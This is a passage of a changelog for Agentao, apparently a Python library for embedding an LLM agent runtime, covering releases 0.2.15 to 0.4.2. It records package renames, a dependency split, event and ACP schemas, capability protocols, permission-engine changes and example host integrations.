- **`ToolExecutor` parallel batches now propagate contextvars** —
  `ThreadPoolExecutor` workers don't inherit the parent thread's
  context, so `contextvars.ContextVar` state set on the orchestration
  thread (host turn IDs, request metadata, structured-logging scopes)
  was lost when tools ran in parallel. Capture
  `contextvars.copy_context()` on the **parent** thread per submission
  and dispatch through `Context.run()` — calling `copy_context()`
  inside the worker would copy the worker's empty context. Each plan
  gets a fresh context (`Context.run()` may be invoked at most once per
  object).

- **MCP `destructiveHint=true` no longer bypasses read-only mode**
  when `readOnlyHint=true` is also set on the same trusted server. The
  conflict resolves security-positive: destructive wins. Caught by
  Codex review during #25's `/simplify` pass.

### Documentation

- **Developer guide §7.6 — WeChat bot blueprint** (mirrored to
  `examples/wechat-bot/`): a long-polling daemon that runs one Agentao
  turn per inbound message, with a `WeChatClient` Protocol that fits
  ilink / wechaty / itchat alike and a contact-scoped permission preset
  (allowlist → `WORKSPACE_WRITE`, otherwise `READ_ONLY`). Up-front
  contrast table draws a hard line between this personal-account path
  and the Official Account / Enterprise WeChat webhook track.
- **Host contract clarifications** — `EventStream.add_observer`
  fan-out documented; new `architecture/embedding-vs-acp.{md,zh.md}`
  decision tree distinguishing in-process embedding vs ACP server vs
  ACP client vs ACP schema surface; internal Transport / `AgentEvent`
  channel documented as a peer surface (`SdkTransport.on_event`) with
  full inventory and stability comparison; new
  `PUBLIC_EVENT_PROMOTION_PLAN.md` staging `MCPLifecycleEvent` and
  `LLMCallEvent` promotion to the stable contract.
- **`examples/protocol-injection/`** — runnable end-to-end sample
  replacing every host→Agentao injection slot with a small adapter
  (in-memory FileSystem, audit-logging ShellExecutor, dict-backed
  MemoryStore, programmatic MCPRegistry). Six smoke tests assert each
  slot is actually consulted; no `OPENAI_API_KEY` required. Wired into
  developer-guide Part 2.2 and Part 4.7.
- **`examples/personas/`** — new home for prompt-configuration
  samples (as opposed to host-integration code). Seeded with
  `daily-driver` (evidence-first daily assistant, citation-format
  table) and `kawaii-buddy` (情绪价值小助手 with mascot board).
- **`examples/skills/`** — host-agnostic skill gallery (#26):
  `zootopia-ppt`, `pro-ppt`, `ocr`, plus bilingual README explaining
  the three `SkillManager` discovery paths and the dual-placement
  story. Co-located skills in `data-workbench`, `ticket-automation`,
  and `batch-scheduler` now carry one-line callouts pointing back to
  the gallery and explaining why they can't be lifted out.
- **`docs/design/permission-hardening-plan.{md,zh.md}` rev 3** —
  status updated to mark PRs 1–5 all landed (PR 1 + PR 2 on
  2026-05-03; PR 3 + PR 4 + PR 5 on 2026-05-04). §10 reframed as
  post-ship follow-ups; only the `bashlex` supersedence of PR 5's
  regex tier remains open.
- **`docs/design/pi-mono-borrow-review.{md,zh.md}`** — decision
  record from surveying ~590 commits in `pi-mono` between v0.66 and
  v0.73. Keep / cut / reframe verdicts for each candidate.

## [0.4.2] — 2026-05-01

### Changed

- **Public package rename: `agentao.harness` → `agentao.host`** (with
  matching renames to public types, schema-export functions, and wire
  schema file names). The host-facing contract package is renamed to
  reflect what it actually is — the surface a host application talks
  to, around the Agentao runtime (the design doc still calls Agentao
  itself the "harness" embedded inside the host). The old names are
  inconsistent under the new package (`from agentao.host import
  HarnessEvent` reads wrong), so the cleanup is bundled.

  Renamed surface:

  | Old | New |
  |---|---|
  | `agentao.harness` (module path) | `agentao.host` |
  | `HarnessEvent` | `HostEvent` |
  | `export_harness_event_json_schema()` | `export_host_event_json_schema()` |
  | `export_harness_acp_json_schema()` | `export_host_acp_json_schema()` |
  | `HarnessReplaySink` | `HostReplaySink` |
  | `harness_event_to_replay_kind()` | `host_event_to_replay_kind()` |
  | `harness_event_to_replay_payload()` | `host_event_to_replay_payload()` |
  | `replay_payload_to_harness_event()` | `replay_payload_to_host_event()` |
  | `docs/schema/harness.events.v1.json` | `docs/schema/host.events.v1.json` |
  | `docs/schema/harness.acp.v1.json` | `docs/schema/host.acp.v1.json` |

  All old names continue to work as deprecated aliases on the
  `agentao.harness` shim package, with one `DeprecationWarning` on
  first import naming the new path. The whole alias surface — package,
  types, functions — is scheduled for removal in 0.5.0.

  Migration is a literal find/replace:

  ```diff
  - from agentao.harness import HarnessEvent, EventStream
  + from agentao.host    import HostEvent,    EventStream

  - from agentao.harness.protocols import FileSystem, ShellExecutor
  + from agentao.host.protocols    import FileSystem, ShellExecutor

  - export_harness_event_json_schema()
  + export_host_event_json_schema()
  ```

  Wire schema bytes are byte-for-byte regenerated from the same
  Pydantic models; the only differences vs. the 0.4.1 snapshots are the
  identifier names (`HostEvent` instead of `HarnessEvent`) and the
  top-level title (`AgentaoHostEvents`). The `v1` lineage is unchanged
  — adding optional fields stays in v1; removing or renaming a field
  still requires a v2 bump.

## [0.4.0] — 2026-05-01

The single break release of the Path A P0 plan
(see `docs/design/path-a-roadmap.md` §3.2). The break is a packaging
change only — no public Python API is renamed, removed, or signature-
changed. The "no-change" upgrade line is `pip install 'agentao[full]'`,
which reproduces the 0.3.x bundled closure exactly (CI-enforced against
a 122-package baseline).

### Breaking changes

- **P0.9 dependency split** — `pip install agentao` now installs only
  the core (7 packages) needed to construct an `Agentao()` instance and
  call `chat()` against an OpenAI-compatible endpoint. CLI, web fetch,
  and Chinese tokenization become opt-in extras.

  | 0.3.x direct dep | 0.4.0 location |
  |---|---|
  | `openai` / `httpx` / `pydantic` / `pyyaml` / `mcp` / `python-dotenv` / `filelock` | core |
  | `rich` / `prompt-toolkit` / `readchar` / `pygments` | `[cli]` |
  | `beautifulsoup4` | `[web]` |
  | `jieba` | `[i18n]` |

  Migration matrix:

  | You are… | Install line |
  |---|---|
  | Embedding host (Python `from agentao import Agentao`) | `pip install agentao` |
  | CLI user (`agentao` console script) | `pip install 'agentao[cli]'` |
  | Want zero behaviour change | `pip install 'agentao[full]'` |

  Closure equivalence is enforced by `tests/test_dependency_split.py`
  against `tests/data/full_extras_baseline.txt` (122 packages frozen
  on 2026-05-01). See `docs/migration/0.3.x-to-0.4.0.md` for the full
  guide.

### Added

- **P0.10 friendly missing-dep error** — running the `agentao` CLI in
  a core-only install (no `[cli]` extra) now exits 2 with a one-line
  actionable message instead of crashing with an opaque
  `ModuleNotFoundError: rich`:

  ```
  agentao CLI requires extra packages (missing: rich).
    pip install 'agentao[cli]'   # CLI surface only
    pip install 'agentao[full]'  # 0.3.x-equivalent closure
  See docs/migration/0.3.x-to-0.4.0.md for details.
  ```

  Implementation: `agentao/cli/__init__.py` defines `entrypoint()`
  inline (no module-level imports of rich / prompt_toolkit / readchar /
  pygments) so the module load itself stays free of CLI deps; every
  `[cli]` dep is preflighted via `importlib.util.find_spec` so a
  partial install (rich present, prompt_toolkit missing) still hits
  the friendly path instead of leaking a "Fatal error" from
  `entrypoints.run_init_wizard`'s broad `except Exception`. All other
  public names in `agentao.cli` lazy-load via PEP 562 `__getattr__`.
  Slow-marked tests in `tests/test_cli_missing_dep_message.py` cover
  the friendly-message path, the post-`[cli]` boot path, the
  no-trace-leak invariant, and the partial-install regression.

- **`docs/migration/0.3.x-to-0.4.0.md`** — full migration guide with
  install matrix, dependency map, common project-shape recipes, and
  a `[full]` fallback for any path the migration may have missed.

### Changed

- **Web tools omitted from the registry without `[web]`** —
  `WebFetchTool` and `WebSearchTool` register only when
  `beautifulsoup4` is importable. In a core install the model never
  sees `web_fetch` / `web_search` in its tool schema (vs. the previous
  behaviour of registering them and failing at execute time with an
  opaque ImportError). Mirrors the existing `bg_store is not None`
  pattern that already conditionally registers the background-agent
  tools.

- **Memory recall degrades gracefully without `[i18n]`** —
  `MemoryRetriever.tokenize()` skips the jieba code path entirely
  when the query has no CJK characters (cheap regex check). On a
  CJK-bearing query in a `[i18n]`-less install, `_cjk_segment()`
  returns an empty set with a one-time warning pointing at
  `pip install 'agentao[i18n]'` instead of silently failing.

- **CI test environment installs `[cli,web,i18n]`** — the existing
  unit-test surface imports `from agentao.cli import AgentaoCLI`,
  the web-fetch tool, and the jieba memory path. The default `Test`
  matrix job now installs those three extras so the suite still
  resolves in the core-split world. The core-only contract is
  independently validated by the smoke job and
  `tests/test_dependency_split.py`.

- **Shared test helper `tests/support/wheel.py`** — `REPO_ROOT`,
  `find_wheel()`, `require_wheel()`, and `make_venv()` centralized
  out of the venv-creation pattern that was duplicated across
  `test_clean_install_smoke.py`, `test_dependency_split.py`, and
  `test_cli_missing_dep_message.py`.

## [0.3.4] — 2026-05-01

Second release executing the **Path A roadmap** (see
`docs/design/path-a-roadmap.md`). Lands the §11 P0.4–P0.8 working set
in five logical commits. Still fully additive — no required code
change to upgrade from 0.3.3 (the only namespace move,
`agentao/display.py` → `agentao/cli/display.py`, had no in-tree
consumers).

### Added

- **P0.4 typing gate** — `agentao.harness` now ships clean under
  `mypy --strict`. New `agentao.harness.protocols` submodule re-exports
  the capability `Protocol` types (`FileSystem`, `ShellExecutor`,
  `MCPRegistry`, `MemoryStore`) plus their value shapes so embedding
  hosts have one stable import path instead of reaching into
  `agentao.capabilities.*`. CI gains a `Typing gate` job; tests cover
  the package, a downstream-shaped consumer, and `__all__` drift.
- **P0.5 lazy imports** — `from agentao import Agentao` no longer pulls
  in the OpenAI SDK, BeautifulSoup, jieba, filelock, or rich (or their
  transitive click/pygments/starlette/uvicorn closure via the MCP SDK).
  Embedded hosts pay only for what they use; the deferred libs load on
  first runtime use. Two new enforcement tests
  (`tests/test_no_cli_deps_in_core.py`, `tests/test_import_cost.py`)
  catch regressions both statically (AST walk for top-level imports
  outside `agentao/cli/`) and at runtime (`python -X importtime`).
- **P0.7 embedded-contract regression tests** — four new test files
  guard the host-facing properties most likely to silently break:
  `tests/test_no_host_logger_pollution.py` (no root-logger mutation
  through import + construction), `tests/test_multi_agentao_isolation.py`
  (two `Agentao()` instances share no state across messages, tools,
  skills, working_directory, or session_id), `tests/test_arun_events_cancel.py`
  (asyncio cancellation propagates to the chat token; events drain;
  no orphan tasks), and `tests/test_clean_install_smoke.py` (slow,
  CI-only — installs the wheel into a fresh venv and runs the README
  embed snippet). A `slow` pytest marker is registered; default runs
  skip it.
- **P0.8 replay schema v1.2 + harness→replay projection** — the
  replay JSONL format gains three harness-projected event kinds
  (`tool_lifecycle`, `subagent_lifecycle`, `permission_decision`) and
  `start_replay()` auto-wires a `HostReplaySink` that observes the
  agent's harness `EventStream` and projects every published event
  into the recorder, so embedded hosts have one audit artifact
  instead of two parallel streams. Each new kind's `oneOf` variant carries a typed payload
  derived from the public Pydantic model in `agentao.harness.models`,
  so a model field rename / removal surfaces as schema drift in CI.
  v1.0 / v1.1 schemas remain frozen and continue to validate older
  replays. New `agentao.harness.replay_projection` module:
  `HostReplaySink` (forward projection), `replay_payload_to_host_event`
  (reverse). The typed payload schemas explicitly allow the sanitizer's
  optional projection metadata (`redaction_hits`, `redacted`,
  `redacted_fields`) so a redacted harness event still validates against
  the v1.2 schema while genuine model drift still surfaces as a property
  mismatch. New `tests/test_host_to_replay_projection.py` covers the
  round trip, validates produced payloads against the v1.2 schema, and
  verifies a redacted payload (with a planted SECRET_PATTERN-shaped
  string) still passes schema validation. `SCHEMA_VERSION` bumps from
  `1.1` → `1.2`.
- **P0.6 five canonical embedding examples** — minimum-shape samples
  that run end-to-end against a fake LLM (no API key) under their own
  `pyproject.toml`: `examples/fastapi-background/` (per-request agent
  + asyncio background task), `examples/pytest-fixture/` (drop-in
  `agent` / `agent_with_reply` / `fake_llm_client` fixtures),
  `examples/jupyter-session/` (one agent per kernel, `events()`
  driving display, with a runnable `session.ipynb`),
  `examples/slack-bot/` (slack-bolt `app_mention` handler with
  channel-scoped `PermissionEngine` injection), and
  `examples/wechat-bot/` (polling daemon with contact-scoped
  `PermissionEngine`, transport-agnostic via a `WeChatClient`
  Protocol — inspired by `Wechat-ggGitHub/wechat-claude-code`). New CI
  `examples` job matrix runs each example's smoke suite in a fresh
  venv. `examples/README.md` gains a top-of-file table mapping each
  host shape to its directory.

### Changed

- **`agentao/display.py` moved to `agentao/cli/display.py`** — the
  `DisplayController` was used only by the CLI. Hosts that imported
  `agentao.display` directly should now import from `agentao.cli.display`
  (no in-tree consumers were affected).

## [0.3.3] — 2026-04-30

First release executing the **Path A roadmap** (see
`docs/design/path-a-roadmap.md`). Pure-additive patch. No required
code change to upgrade.

### Added

- **PEP 561 `py.typed` marker** — `agentao/py.typed` ships in wheel
  and sdist so downstream `mypy` / `pyright` consumers pick up
  Agentao's type hints instead of treating the package as untyped.

### Changed

- **README leads with embedding (`## Embed in 30 lines`)** — the
  CLI walkthrough is preserved verbatim under `## CLI Quickstart`.
  Reflects the locked Path A positioning: `agentao` is primarily a
  library to embed in Python hosts.

### Internal

- CI smoke job now asserts `py.typed` presence in the installed
  wheel and verifies bare `Agentao(...)` construction (the README
  snippet, verbatim) succeeds without env discovery or network.

## [0.3.1] — 2026-04-30

Added-only patch in the 0.3.x series. Lands the **embedded harness
contract** as the stable host-facing API surface for embedding
Agentao: typed event stream, JSON-safe permission snapshot, and
checked-in JSON schema snapshots for both events and ACP payloads.
No required code change to upgrade from 0.3.0.

### Added

- **`agentao.harness` public package** — the host-facing
  compatibility boundary for embedding Agentao. Exports the
  Pydantic event models, the `EventStream` primitive, the
  `ActivePermissions` snapshot, and schema export helpers:
  ```python
  from agentao.harness import (
      ActivePermissions,
      EventStream,
      StreamSubscribeError,
      HostEvent,
      ToolLifecycleEvent,
      SubagentLifecycleEvent,
      PermissionDecisionEvent,
      RFC3339UTCString,
      export_host_event_json_schema,
      export_host_acp_json_schema,
  )
  ```
  Internal runtime types (`AgentEvent`, `ToolExecutionResult`,
  `PermissionEngine`) are intentionally **not** re-exported — the
  harness package is the version-stable boundary. Hosts that target
  only `agentao.harness` (plus the `Agentao(...)` constructor and
  the new methods below) stay forward-compatible across releases.

- **`Agentao.events(session_id: str | None = None)`** — async
  iterator over `HostEvent`. No replay; bounded backpressure
  (slow consumers block the producer for matching events rather
  than dropping them). Same-session ordering is guaranteed; within
  one `tool_call_id`, `PermissionDecisionEvent` precedes
  `ToolLifecycleEvent(phase="started")`. MVP supports one stream
  consumer per `Agentao` instance; a second concurrent subscriber
  for the same `session_id` filter raises `StreamSubscribeError`.

- **`Agentao.active_permissions() -> ActivePermissions`** — JSON-safe
  snapshot of the active permission policy (`mode`, `rules`,
  `loaded_sources`). Cached; invalidated on `set_mode()` and on
  `add_loaded_source(...)` with a new label.

- **`PermissionEngine.active_permissions()` + `add_loaded_source()`**
  — engine-level snapshot getter and a host-injection point for
  provenance labels. `loaded_sources` carries stable string labels:
  `preset:<mode>`, `project:<path>`, `user:<path>`,
  `injected:<name>`. MVP intentionally does not expose per-rule
  provenance.

- **Three public lifecycle event families:**
  - `ToolLifecycleEvent` — phase ∈ `{started, completed, failed}`;
    cancellation surfaces as `phase="failed", outcome="cancelled",
    error_type=None`. Raw args / outputs are never present on the
    public payload (redacted/truncated `summary` only).
  - `SubagentLifecycleEvent` — phase ∈ `{spawned, completed, failed,
    cancelled}` (cancelled is a distinct phase here). Parent/child
    ids captured at spawn time, not inferred at completion.
  - `PermissionDecisionEvent` — fires on every decision
    (`allow` / `deny` / `prompt`), not only deny/prompt. Per-call
    `decision_id`; `matched_rule` projected when a rule fires,
    `None` on fallback semantics.

- **ACP host-facing Pydantic schema** (`agentao.acp.schema`) —
  `initialize`, `session/new`, `session/load`, `session/prompt`,
  `session/cancel`, `session/setModel`, `session/setMode`,
  `session/listModels`, `session/update` notifications,
  `request_permission`, `ask_user`, and the shared `AcpError`
  envelope as Pydantic models.

- **JSON schema snapshots** under `docs/schema/`:
  `host.events.v1.json` (events + permissions) and
  `host.acp.v1.json` (ACP payloads). Generated from the Pydantic
  models, byte-equality-checked by `tests/test_host_schema.py`
  and `tests/test_acp_schema.py`. A model change that shifts the
  wire form must update the snapshot in the same PR.

- **CI fast-fail schema drift check** —
  `scripts/write_host_schema.py --check` runs in `.github/workflows/ci.yml`
  Job 0 alongside the existing replay-schema check, so harness
  schema drift fails CI before the test matrix.

- **Runtime identity helpers** (`agentao.runtime.identity`,
  internal) — `session_id` / `turn_id` / `tool_call_id` /
  `decision_id` generation and normalization. Public events depend
  on stable id propagation; the helpers are not re-exported from
  `agentao.harness`.

- **`examples/host_events.py`** — single-file runnable demo
  showing `agent.events()` + `agent.active_permissions()` wired
  alongside `agent.arun(...)` via `asyncio.gather`. Exits cleanly
  with instructions when `OPENAI_API_KEY` is missing.

- **`docs/reference/host-api.md`** + `docs/reference/host-api.zh.md` — public
  API reference, schema-snapshot policy, runtime identity contract,
  and event delivery semantics. **`docs/design/embedded-host-contract.md`**
  documents the design decision and non-goals.

- **`docs/guides/embedding.md` §7 "Host-facing harness contract"** — full
  embedding-shaped walkthrough with the `asyncio.gather` pattern;
  §8 migration guide extended with a "From 0.3.0" subsection.

- **Developer guide updates** — Appendix A.10 lists the
  `agentao.harness` exports; A.1 Methods table marks `events()` and
  `active_permissions()` as `(0.3.1+)`; Part 4.2 adds an admonition
  distinguishing `HostEvent` (host-stable) from `AgentEvent`
  (internal); Part 5.4 gains a "Reading the active policy from the
  host" subsection.

### Changed

- `agentao.runtime.sanitize.normalize_tool_calls` now synthesizes a
  UUID4 `tool_call_id` when the LLM provider returns a missing or
  empty `id`, using the same `runtime.identity.normalize_tool_call_id`
  helper the planner uses downstream. Strict Chat Completions APIs
  reject mismatched `tool_call_id` between assistant and tool roles;
  before this fix, a missing provider id left the assistant message
  with no id while the planner synthesized one for the tool result,
  producing a 400 on the next turn.

- `cli /status` permission-mode banner now reads from
  `agent.active_permissions()` instead of reaching into private
  `PermissionEngine` state, and displays `loaded_sources` for
  transparency. The CLI consumes the same public surface that
  external embedders see.

- ACP `session/new` and `session/load` now bind the session id onto
  the agent at session creation/load time so harness lifecycle
  events for that session carry the id the host knows it by.

### Dependencies

- **New direct dependency: `pydantic>=2`.** If your environment
  pins Pydantic v1, lift the pin before upgrading.

### Notes

- This is an **Added-only patch** — the 0.3.x series treats
  additive public surfaces as patch-eligible during pre-1.0. Strict
  SemVer consumers should read it as equivalent to a minor bump.
- Public events deliberately omit raw tool args, raw stdout/stderr,
  raw diffs, and MCP raw responses. Only redacted/truncated
  `summary` / `task_summary` / `reason` strings reach hosts.

## [0.3.0] — 2026-04-29

### Added

- **`MCPRegistry` capability protocol** (Issue #17). Embedded hosts
  can now enumerate MCP servers from any source (in-process dict,
  plugin system, dynamic discovery, remote registry) without writing
  to `.agentao/mcp.json`. Two default implementations ship in
  `agentao.mcp.registry`: `FileBackedMCPRegistry` (CLI/ACP default —
  reads `<wd>/.agentao/mcp.json` + `~/.agentao/mcp.json`,
  byte-equivalent to the pre-Protocol behavior) and
  `InMemoryMCPRegistry` (programmatic counterpart for hosts and
  tests). Re-exported from `agentao.capabilities` for symmetry with
  `FileSystem` / `MemoryStore`:
  ```python
  from agentao.capabilities import (
      MCPRegistry, FileBackedMCPRegistry, InMemoryMCPRegistry,
  )
  ```
- `Agentao(mcp_registry=...)` keyword. Mutually exclusive with
  `mcp_manager=` (which is the pre-built construction outcome — the
  registry is the config source for construction). Bare
  `Agentao(working_directory=...)` outside the factory still falls
  back to `load_mcp_config` so existing CLI-shaped scripts keep
  working.

- **`MemoryStore` capability protocol** (Issue #16). Embedded hosts
  can now swap memory backends — Redis, Postgres, in-process dict,
  remote API — without subclassing or forking `MemoryManager`. The
  `SQLiteMemoryStore` default is unchanged and remains the CLI/ACP
  backing store. Re-exported from `agentao.capabilities` for symmetry
  with `FileSystem` / `LocalFileSystem` / `ShellExecutor`:
  ```python
  from agentao.capabilities import MemoryStore, SQLiteMemoryStore
  ```
- `SQLiteMemoryStore.open(path)` — strict path-based constructor that
  creates the parent dir and propagates `OSError` / `sqlite3.Error`
  on failure. Use this for the user-scope store where a failure
  should disable the scope rather than silently degrade.
- `SQLiteMemoryStore.open_or_memory(path)` — graceful constructor
  that degrades to `:memory:` on `OSError` / `sqlite3.Error`. Use
  this for the project-scope store where a missing DB is preferable
  to a crashed agent (matches the pre-#16 ACP fault-tolerance).
  The two classmethods make the asymmetry between
  project-falls-back and user-disables explicit at every call site;
  no boolean disambiguation needed.

### Changed

- `agentao.embedding.build_from_environment()` now constructs a
  `FileBackedMCPRegistry(project_root=wd, user_root=user_root())` and
  passes it to `Agentao` as `mcp_registry=`. CLI and ACP behavior is
  unchanged because the registry resolves the same files. Hosts that
  want programmatic registration pass an explicit `mcp_registry=`
  (or any `MCPRegistry`-compatible object) to override the default.
- `agentao.memory.MemoryStore` is no longer re-exported from
  `agentao.memory` — the canonical home is `agentao.capabilities`.
  Re-exporting it from the memory package would force
  `import agentao.memory` to load all of `agentao.capabilities`,
  which after Issue #17 transitively pulls the MCP SDK and breaks
  the `tests/test_memory_decoupling.py` decoupling guarantee.

- `MemoryManager(project_store=..., user_store=...)` now accepts
  pre-built `MemoryStore` instances. Path-based construction (the
  pre-#16 shape) moves to the call site:
  ```python
  # before:
  mgr = MemoryManager(project_root=p, global_root=g)
  # after:
  mgr = MemoryManager(
      project_store=SQLiteMemoryStore.open_or_memory(p / "memory.db"),
      user_store=SQLiteMemoryStore.open(g / "memory.db") if g else None,
  )
  ```
  CLI and ACP users see no change because the factory
  (`agentao.embedding.build_from_environment()`) absorbs the new
  construction shape internally.
- The `:memory:` fallback for unwritable project DBs has moved from
  `MemoryManager.__init__` into `SQLiteMemoryStore.open_or_memory`.
  Behavior is observably identical: project store still degrades to
  `:memory:` on `OSError` / `sqlite3.OperationalError`, user store
  is still disabled with a warning on the same errors.
- `agentao.memory.MemoryManager` no longer imports `sqlite3` and has
  no filesystem knowledge. Embedded hosts that construct it directly
  with custom stores see zero disk I/O from the manager.

### Removed

- `MemoryManager.__init__(project_root=, global_root=)` — replaced by
  the explicit-store signature above. **Migration:** build the stores
  via `SQLiteMemoryStore.open_or_memory(path)` (or `.open(path)`) and
  pass them as `project_store=` / `user_store=` kwargs.
- `MemoryManager._project_root` / `MemoryManager._global_root` private
  attributes are gone. Tests / introspectors that probed these
  should read `manager.project_store.db_path` (or accept that a
  swapped backend may not expose any path at all).

### BREAKING

- **`Agentao(working_directory=)` is now required** (Issue #14, the
  hard break promised in the 0.2.16 soft-deprecation cycle).
  `working_directory` is a required keyword argument; calling
  `Agentao()` without it raises `TypeError` from Python's signature
  dispatch — there is no longer a `Path.cwd()` lazy fallback. Two
  Agentao instances created with different `working_directory`
  values report independent paths even in the same process; an
  `os.chdir` inside the host has no effect on an already-constructed
  Agentao. **Migration:** pass an explicit `Path` (preferred for
  embedded hosts), or use
  `agentao.embedding.build_from_environment()` for CLI-style
  auto-detection from the surrounding `cwd` / `.env` / `.agentao/`.
  CLI and ACP behavior is unchanged because both already route
  through the factory; the audit confirmed `os.chdir` is never
  called inside `agentao/`, so no mid-process cwd retargeting is
  affected.

### Removed

- `Agentao.__init__` no longer emits a `DeprecationWarning` when
  `working_directory` is missing — the warning was the 0.2.16
  one-cycle migration aid and is now obsolete because the argument
  is required at the signature level.
- `Agentao._explicit_working_directory` private attribute renamed
  to `Agentao._working_directory` (always populated, never
  `Optional`). External code should not read this; callers should
  use the `agent.working_directory` property.
- `Agentao.working_directory` property no longer falls back to
  `Path.cwd()`. The "lazy cwd" branch (`agent.py:376-378` in
  0.2.16) is deleted; the property now returns the frozen value
  unconditionally.

---

## [0.2.16] — 2026-04-28

Maintenance release that completes the **embedded-harness M2/M3
milestones**. `Agentao(...)` is now a pure-injection construction
surface: nothing in the constructor implicitly reads `os.environ`,
`Path.home()`, `Path.cwd()`, or `<wd>/.agentao/*.json` unless the
caller routes through `agentao.embedding.build_from_environment()`.
CLI and ACP both go through the factory, so end-user behavior is
unchanged; embedded hosts get a deterministic, side-effect-free
construction surface plus an `await agent.arun(...)` async path,
opt-in `replay` / `sandbox` / `bg_store`, and a
`DeprecationWarning` for `Agentao()` constructed without
`working_directory=` (a `TypeError` in `0.3.0`).

See [`docs/releases/v0.2.16.md`](docs/releases/v0.2.16.md) for the
release summary and maintainer checklist.

### Added

- **Embedded harness foundations** (Issues #9-#13). Agentao is now
  positioned as an embedded agent runtime that hosts can drop into
  their own apps without the implicit cwd/env/.agentao/ side effects
  the CLI relies on. Headline pieces:
  - `agentao.capabilities.FileSystem` / `ShellExecutor` protocols
    plus `LocalFileSystem` / `LocalShellExecutor` defaults. File,
    search, and shell tools route through them, so embedded hosts
    can swap in Docker exec, virtual filesystems, or remote runners
    without monkey-patching `subprocess` / `pathlib`.
  - `agentao.embedding.build_from_environment(...)` factory that
    captures every implicit `.env` / `.agentao/permissions.json` /
    `.agentao/mcp.json` / cwd read in one place. CLI and ACP route
    through it so subsystem fallbacks become dead code from their
    perspective.
  - `Agentao.__init__` accepts explicit injections for
    `llm_client`, `logger`, `memory_manager`, `skill_manager`,
    `project_instructions`, `mcp_manager`, `filesystem`, and
    `shell`. When `skill_manager` or `project_instructions` is
    injected, the auto-discovery / disk-read paths are skipped.
  - `Agentao.arun(...)` async surface that bridges sync chat
    internals through `loop.run_in_executor`. Async hosts can
    `await agent.arun(...)` without rolling their own thread
    bridge; cancellation, replay, and `max_iterations` behave
    identically across `chat()` and `arun()`.
- Sub-agent construction in `agentao/agents/tools.py` no longer
  re-reads provider env vars (`{PROVIDER}_API_KEY` / `_BASE_URL`).
  Children inherit the parent's already-resolved LLM config so a
  mid-run env mutation cannot create a credential split.

### Changed

- **`Replay` / `Sandbox` / `BackgroundTaskStore` are now opt-in**
  (Issue 9 of the embedded-harness epic). `Agentao.__init__` accepts
  three new keyword-only kwargs: `replay_config`, `sandbox_policy`,
  and `bg_store`. Each defaults to `None`, which now means *fully
  disabled* — embedded hosts that didn't ask for the feature pay
  zero cost. `agentao.embedding.build_from_environment()` constructs
  CLI defaults for all three (anchored to the session's working
  directory) and passes them explicitly, so CLI and ACP behavior is
  unchanged. Callers can pass `bg_store=None` etc. as a factory
  override to disable a feature even on the CLI path.
  - When `bg_store=None`: `check_background_agent` and
    `cancel_background_agent` are not registered, the chat loop's
    background-notification drain short-circuits, and the
    `run_in_background` field is **schema-level removed** from
    sub-agent tool definitions (not expose-then-error). The LLM
    cannot be tempted to call a disabled feature, and ACP / OpenAI
    tool catalogs do not advertise it. `/agent bg|dashboard|cancel|
    delete|logs|result` CLI subcommands short-circuit with a clear
    warning when invoked against an Agentao with `bg_store=None`.
  - When `sandbox_policy=None`: `ToolRunner` runs shell commands
    without the macOS sandbox-exec wrapper.
  - When `replay_config=None`: no `<wd>/.agentao/replay.json` is
    read at construction time; `Agentao._replay_config` falls back
    to the no-op `ReplayConfig()` default.

- **Subsystem constructors no longer fall back to `os.environ` /
  `Path.cwd()` / `Path.home()`** (Issue 5 of the embedded-harness
  epic, PR 3b). Callers must now supply explicit arguments — CLI,
  ACP, and `agentao.embedding.build_from_environment()` already do,
  so end-user behavior is unchanged. Direct constructions in
  embedded-host code or test code may break; the migration is to
  pass the previously-implicit values explicitly.
  - `LLMClient(api_key=, base_url=, model=)` are required keyword
    arguments; `temperature` defaults to `0.2` and `max_tokens` to
    `65536` in code (no more `LLM_TEMPERATURE` / `LLM_MAX_TOKENS`
    env reads). `Agentao` now also accepts a top-level
    `max_tokens=` kwarg that forwards to `LLMClient`. The factory
    is the single place that resolves `LLM_PROVIDER` /
    `*_API_KEY` / `*_BASE_URL` / `*_MODEL` / `LLM_TEMPERATURE` /
    `LLM_MAX_TOKENS`.
  - `PermissionEngine(project_root=)` is required; new keyword-only
    `user_root=` (defaults to `None`) replaces the implicit
    `Path.home() / ".agentao"` user-rules read. The factory and ACP
    `session/new` / `session/load` pass both roots explicitly.
  - `load_mcp_config(project_root=)` is required; new keyword-only
    `user_root=` (defaults to `None`) replaces the implicit
    `Path.home() / ".agentao"` user-scope read. `save_mcp_config()`
    drops `global_config: bool` in favor of an explicit
    `config_dir: Path`. CLI `/mcp add` / `/mcp remove` resolve the
    project directory through `cli.agent.working_directory`
    instead of `Path.cwd()`.
  - `Agentao.__init__` no longer defaults `MemoryManager`'s
    `global_root` to `Path.home() / ".agentao"` when no
    `memory_manager` is injected; pure-injection construction is
    now project-scope only. CLI / ACP receive the user root through
    the factory exactly as before.

### Deprecated

- `Agentao()` without `working_directory=` emits a `DeprecationWarning`
  and will become a `TypeError` in 0.3.0. Pass an explicit `Path` —
  or use `agentao.embedding.build_from_environment()` for CLI-style
  cwd / `.env` / `.agentao/` auto-discovery.

---

## [0.2.15] — 2026-04-27

Maintenance follow-up to `0.2.14`. Headline: **ACP control-plane
parity** — `session/set_model`, `session/set_mode`, and
`session/list_models` handlers land so ACP clients (Zed and others)
can drive model switching, permission-mode toggles, and capability
discovery on a live session. The same release fixes three
correctness gaps around the ACP stdio channel and streaming
`reasoning_content`.

### Added

- **`session/set_model` handler** (`agentao/acp/session_set_model.py`):
  apply `model` / `contextLength` / `maxTokens` independently on a
  running session via `agent.set_model()` and `agent.context_manager.max_tokens`
  / `agent.llm.max_tokens`. Each knob is optional; partial requests
  do not reset untouched fields. Holds the session's idle turn lock
  so an in-flight `session/prompt` cannot observe a mid-stream
  change. Conversation history and tool state are preserved.
- **`session/set_mode` handler** (`agentao/acp/session_set_mode.py`):
  toggle `PermissionEngine` mode (`default` / `acceptEdits` /
  `bypassPermissions` / `plan`) per session via
  `permission_engine.set_mode(...)`.
- **`session/list_models` handler** (`agentao/acp/session_list_models.py`):
  call `agent.list_available_models()` and cache the result on
  `AcpSessionState.last_known_models`. On provider lookup failure,
  returns the cached list plus a `warning` field instead of a
  JSON-RPC error so transient provider outages don't blank the UI.
- **Shared session-validation helper**
  (`agentao/acp/_handler_utils.py`): single point for "does this
  `session_id` exist, is it ours, did the client send a well-formed
  request" so each new handler does not re-derive the contract.
- **Streaming `reasoning_content` capture** (`agentao/llm/client.py`):
  thinking-model output arriving on the streaming `delta` is now
  forwarded the same way as the non-streaming
